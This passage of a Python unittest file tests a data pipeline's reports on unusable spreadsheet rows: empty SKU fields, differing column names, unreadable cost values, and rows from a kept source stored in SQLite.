        self.assertIn('10 of 40 rows from Shop cannot be used: lines.sku is empty. The names in those rows are "Product code", "Cost"', report.text)
        self.assertNotIn("repeat the same", report.text)
        self.assertTrue(self.judge(self.names("Code", "CODE", "Product code")).ok)

    def test_each_kind_of_sheet_says_its_own_names(self):
        """Uma frase só, com os nomes de uma e a conta de todas, fez um agente culpar a coluna errada."""
        said = self.judge(self.names("Code")).text
        self.assertIn('10 of 40 rows from Shop cannot be used: lines.sku is empty. The names in those rows are "CODE", "Cost"', said)
        self.assertIn('10 of 40 rows from Shop cannot be used: lines.sku is empty. The names in those rows are "Product code", "Cost"', said)

    def test_the_total_at_the_end_of_a_sheet_does_not_stop_a_repair(self):
        self.lines.append({"file": "list-3.csv", "line": 10, "data": {"Product code": None, "Cost": "49,50"}})
        self.world.poll()
        report = self.judge(self.names("Code", "CODE", "Product code"))
        self.assertTrue(report.ok, report.text)
        self.assertIn('1 of 41 rows from Shop still cannot be used, like {"Product code": null, "Cost": "49,50"}', report.waits)
        self.assertIn('11 of 41 rows from Shop cannot be used', self.judge(self.names("Code", "CODE")).text)

    def test_a_column_that_came_and_cannot_be_read(self):
        for one in self.lines[20:]:
            one["data"]["Price"] = one["data"].pop("Cost").replace(",", ".")
        new = json.loads(self.names("Code", "CODE", "Product code")[DESIGN])
        new["nodes"][0]["add"]["lines"]["cost"]["from"] = "data.Cost | data.Price"
        self.refused({**self.world.running, DESIGN: json.dumps(new).encode()}, 'lines.cost came in 40 rows and cannot be read in 20 of them: ".*" does not fit "decimal"')


class Kept(Case):
    def test_the_rows_of_a_source_that_is_kept(self):
        nodes = [{"id": "shop", "title": "Shop", "kind": "source", "connector": "shop", "start": {"every": "15m"}, "keep": True},
                 {"id": "table", "title": "Table", "kind": "destination", "after": ["shop"], "connector": "sqlite", "key": ["order_id"],
                  "config": {"table": "rows", "file": str(self.parts.home.resolve() / "rows.sqlite3")}}]
        world = Broken(self, self.parts, mode="live", code=API, name="daily-orders", nodes=nodes)
        world.answer = lambda seen: (200, {"data": [{"id": 1, "total": "9.50"}, {"id": 2, "total": "3.00"}], "now": 2})
        self.assertEqual(evidence.past(world.place, world.pipeline, "none", self.parts.now()).kept, {"shop": []})
        world.poll()
        rows = evidence.past(world.place, world.pipeline, "none", self.parts.now()).kept["shop"]
        self.assertEqual([(row["_table"], row["order_id"], str(row["total"])) for row in rows], [("orders", "1", "9.50"), ("orders", "2", "3.00")])


if __name__ == "__main__":
    unittest.main()
